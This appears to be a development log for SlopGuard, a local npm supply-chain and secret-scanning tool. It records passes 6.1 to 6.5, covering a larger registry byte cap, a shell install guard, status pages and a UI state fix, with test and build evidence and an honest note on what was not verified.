grep -rnE "#[0-9a-fA-F]{3,8}" src/ --exclude="theme.ts"
                     → ZERO_INLINE_HEX_CONFIRMED
public lowercase     → PUBLIC_LOWERCASE_CONFIRMED
rm -rf .slopguard    → RUNTIME_REMOVED=yes
find . -maxdepth 3 -name ".tmp-*" → no output
3001–3007            → http=000 on every port after teardown
```

New coverage: the 16 MiB constant plus a 300 KB packument accepted (the retired cap would have refused
it) and a 17 MiB stream aborted with `REGISTRY_RESPONSE_TOO_LARGE`; `executeProjectAction` mirrors a real
audit into an injected central root exactly once; `/` renders both sections, all three steps, the Live
checkbox checked by default, and the one-step buttons after the details open, with no console errors and no
horizontal overflow at `1440x900` and `375x812`.

The only failure during the pass was my own test assertion (`emitted` was 17 because a `ReadableStream`
pulls ahead of the reader), not the cap: the abort itself fired, so the assertion was dropped and the suite
went green on the re-run.

Pass 6.1 is complete and committed; the next pass uses `3008`.

### Pass 6.2 — COMPLETE

Objective: make a live audit of a heavy package (`next`, whose full packument exceeds 16 MiB) finish,
and turn a raw Step 3 failure into plain English while keeping the exact technical detail.

Delivered:
- `src/lib/constants/security.ts`: `MAX_REGISTRY_RESPONSE_BYTES` `16_777_216` → `67_108_864` (64 MiB); the
  chunk-by-chunk abort in `registry-client.ts` is unchanged, so memory stays bounded.
- `src/lib/project/project-errors.ts`: pure `formatFriendlyActionError(raw)` translating byte-limit and
  network/timeout failures into plain-English headlines.
- `src/components/dashboard/project-launcher.tsx`: Step 3 shows the plain-English message with the exact raw
  detail underneath in `TEXT_MUTED`.
- `DEFAULT_UI_PORT` `3008`; `start-slopguard.bat`, `playwright.config.ts`, CLI help and every unit/E2E origin follow.
- `tests/unit/supply-chain-cli.test.ts`: cap is `67_108_864`, and a 65 MiB stream still aborts with
  `REGISTRY_RESPONSE_TOO_LARGE`.
- `tests/unit/project-actions.test.ts`: `formatFriendlyActionError` translates byte-limit, network and unknown failures.

Gate evidence:

```
npm test             → 186 passed (12 files)
npx tsc --noEmit     → TSC_EXIT=0
npm run lint         → LINT_EXIT=0
npm run build        → BUILD_EXIT=0
npx playwright test  → 34 passed (14.2s) on http://127.0.0.1:3008
ZERO_INLINE_HEX_CONFIRMED · RUNTIME_REMOVED=yes · 3001–3008 http=000
```

### Pass 6.3 — COMPLETE

Objective: stop a risky `npm install` before npm runs it, configure the protected project for AI coding
agents, and audit a staged `package.json` — with no Pass 0–6.2 invariant weakened.

Delivered:
- `src/lib/project/shell-guard.ts`: `installShellNpmGuard` / `getShellNpmGuardStatus`. A marker-bounded
  `npm()` function in `<home>/.bashrc` and both Windows PowerShell profiles intercepts
  `install`/`i`/`add`/`isntall`, ignores flags and local `.`/`/` paths, runs `check <pkgs> --json`, and
  returns `1` with `[SlopGuard] Blocked risky package install` before `command npm "$@"`.
- `src/lib/project/marked-block.ts`: `replaceMarkedBlock` — refresh-in-place replacement that follows the
  host file's line endings, shared by the profile blocks and `AGENTS.md`.
- `src/lib/project/project-actions.ts`: `ensureProjectAgentGuard` writes the AI-agent rule between
  `<!-- slopguard:start -->` and `<!-- slopguard:end -->`; `protect` calls it automatically.
- `src/lib/secrets/hook-installer.ts`: `pre-commit` runs `scan-staged`, then also
  `audit --manifest package.json` when the index stages `package.json`.
- `src/lib/api/project-handler.ts` + `src/app/api/project/shell-guard/route.ts`: `POST { action }`, `403`
  foreign origin, `415` non-JSON, `400` unknown action, `Cache-Control: no-store`.
- `ProjectLauncher`: an "Automatic Terminal Protection (Hands-Free)" card with a 1-click install and a
  plain-English status line; the Step 3 protect summary names the AGENTS.md rule and commit audit.
- `DEFAULT_UI_PORT` `3009`; `start-slopguard.bat`, `playwright.config.ts`, CLI help and every unit/E2E
  origin follow.

Gate evidence:

```text
npm test             → 195 passed (13 files)
npx tsc --noEmit     → TSC_EXIT=0
npm run lint         → LINT_EXIT=0
npm run build        → BUILD_EXIT=0 (ƒ /api/project/shell-guard in the route table)
npx playwright test  → 36 passed (14.7s) on http://127.0.0.1:3009
ZERO_INLINE_HEX_CONFIRMED · PUBLIC_LOWERCASE_CONFIRMED · RUNTIME_REMOVED=yes
find . -maxdepth 3 -name ".tmp-*" → no output
3001–3009            → http=000 (3008 held a leftover `next start -p 3008`, PID 21036, stopped)
```

### Pass 6.4 — COMPLETE

Objective: answer “am I still protected?” in one place, in everyday words, without losing a single rule id,
score or raw detail, and clean up the four existing tabs.

Delivered:
- `src/lib/project/project-status.ts`: `getProjectsProtectionStatus({ baseParentDir, centralRoot, homeDir,
  psProfilePaths })` returns the terminal-guard state plus one `ProjectProtectionStatus` per sibling folder:
  `hookStatus` (`UP_TO_DATE` / `OUTDATED` / `MISSING` / `NO_GIT`), `hasAgentGuard`, `lastScanAt`,
  `lastScanSummary`, `packageJsonChangedSinceScan`, `protectionLevel`, `statusHeadline` and `rerunAdvice`.
- `src/lib/dashboard/plain-english.ts`: client-safe `formatProjectScanTime` (UTC, deterministic, so
  hydration cannot mismatch) and `describeProjectScan`.
- `src/lib/api/project-handler.ts` + `src/app/api/project/status/route.ts`: `GET /api/project/status`, loopback
  only, `405` for other methods, `Cache-Control: no-store`, no client-supplied root.
- `src/app/status/page.tsx` + `src/components/dashboard/project-status-view.tsx`: system-wide terminal card
  (Git Bash / PowerShell on/off, 1-click install) and per-project cards with a four-item checklist, the
  explicit “Do I need to run Protect My Project again?” answer with reasons, and 1-click
  Protect/Refresh (`POST /api/project/action`, `offline: false`) followed by `router.refresh()`.
- `src/components/shell/PrimaryNav.tsx`: Overview, Project Status, App Packages, Passwords & Secrets, Self-Test,
  with `aria-current="page"` on the active tab.
- `views.tsx`: `/` is now exactly two sections — Quick Protect and Your Safety Summary (four everyday metrics,
  plain-English activity, links); the technical telemetry block and CLI cheat-sheet were removed, and every
  rule id, weight, score, digest and threshold survives on `/supply-chain`, `/secrets` and `/benchmark`.
- `/supply-chain`: everyday status words (Safe to use / Needs caution / Blocked) beside the numeric score, with
  signal codes and weights inside the expandable detail. `/secrets`: plain rule descriptions with masked
  previews. `/benchmark`: Self-Test wording with plain category descriptions.
- `DEFAULT_UI_PORT` `3010`; `start-slopguard.bat`, `playwright.config.ts`, CLI help and every unit/E2E origin follow.

Gate evidence:

```text
npm test             → 205 passed (14 files)
npx tsc --noEmit     → TSC_EXIT=0
npm run lint         → LINT_EXIT=0
npm run build        → BUILD_EXIT=0 (ƒ /api/project/status and ƒ /status in the route table)
npx playwright test  → 40 passed (17.1s) on http://127.0.0.1:3010
ZERO_INLINE_HEX_CONFIRMED · PUBLIC_LOWERCASE_CONFIRMED
rm -rf .slopguard    → RUNTIME_REMOVED=yes
find . -maxdepth 3 -name ".tmp-*" → no output
3001–3010            → http=000 on every port after teardown
```

One build failure occurred and was fixed at the cause: `/status` is a client component and imported the
formatters from `project-status.ts`, which pulls `node:child_process`; the pure formatters moved to
`src/lib/dashboard/plain-english.ts`. One E2E assertion failed once because `CRITICAL` is now rendered as
“Blocked”; the assertion was corrected and the suite passed on the next run. No gate failed twice.

### Pass 6.5 — COMPLETE

Objective: make the `/status` terminal card agree with itself after its own button is pressed — the two
shell labels must never read `Off` while the card says terminal protection is on.

Root cause (two independent defects, both at the boundary between the guard module and the panel):
- `installShellNpmGuard` returns `ShellNpmGuardStatus` (`bashInstalled`, `powershellProfiles`) plus
  `writtenPaths`, and `POST /api/project/shell-guard` forwarded that body unchanged. The panel reads
  `gitBashConfigured` / `powerShellConfigured`, so both arrived `undefined` and rendered `Off`, while
  `installed: true` flipped the button to **Refresh Terminal Auto-Guard**.
- `ProjectStatusView` seeded `useState(status.shellGuard)` once. `router.refresh()` re-rendered the page on
  the server, but the initializer never re-ran, so the card kept its first-render booleans until a full
  browser reload.

Delivered:
- `src/lib/project/project-status.ts`: new exported `toSystemTerminalGuardStatus(status)` — one canonical
  mapper used by `getProjectsProtectionStatus` as well.
- `src/lib/api/project-handler.ts`: both the `install` and `status` branches of `handleProjectShellGuard`
  now answer in `SystemTerminalGuardStatus`; `writtenPaths` and `bashInstalled` no longer leak to the UI.
- `src/components/dashboard/project-status-view.tsx`: `sameGuardStatus` + render-phase adoption of
  refreshed props, so a server refresh replaces the stale local booleans without a reload or an effect.
- `DEFAULT_UI_PORT` `3011`; `start-slopguard.bat`, `playwright.config.ts`, CLI help and every unit/E2E
  origin follow.
- New tests: `tests/unit/project-status-guard-sync.test.ts` (3 cases, written and run red first) and
  `tests/e2e/status-guard.spec.ts` (real click on **Refresh Terminal Auto-Guard** against a mocked route,
  asserting both labels stay `On` and the page did not reload).

Red-first evidence (before the fix, `npx vitest run tests/unit/project-status-guard-sync.test.ts`):

```text
FAIL  POST /api/project/shell-guard install response > carries gitBashConfigured and powerShellConfigured
      expected undefined to be true
FAIL  ... > equals the status the panel re-reads on refresh, so no label can disagree
      -   "gitBashConfigured": true      +   "bashInstalled": true, "writtenPaths": [...]
FAIL  ... > keeps the status branch canonical as well
      expected undefined to be true
 Test Files  1 failed (1)
      Tests  3 failed (3)
```

One existing assertion in `tests/unit/shell-guard.test.ts` pinned the old leaky body
(`install.body["bashInstalled"]`). It was tightened to the canonical names, plus
`bashInstalled` must now be `undefined` on the wire — the contract this pass changes, not a weakened test.

Gate evidence:

```text
npx vitest run       → 208 passed (15 files)
npx tsc --noEmit     → TSC_EXIT=0
npm run lint         → LINT_EXIT=0
npm run build        → BUILD_EXIT=0 (ƒ /api/project/shell-guard, ƒ /api/project/status, ƒ /status)
npx playwright test  → 42 passed (18.2s) on http://127.0.0.1:3011
  ok 21 [desktop] › refreshing the terminal auto-guard keeps Git Bash and PowerShell On
  ok 42 [mobile]  › refreshing the terminal auto-guard keeps Git Bash and PowerShell On
ZERO_INLINE_HEX_CONFIRMED · PUBLIC_LOWERCASE_CONFIRMED
find . -maxdepth 3 -name ".tmp-*" → no output
3001–3011            → http=000 on every port after teardown
```

Not verified: the click was exercised only against a mocked `/api/project/shell-guard` response, so no real
`~/.bashrc` or PowerShell profile was written. The install path itself remains covered by the unit tests
with injected temporary homes.
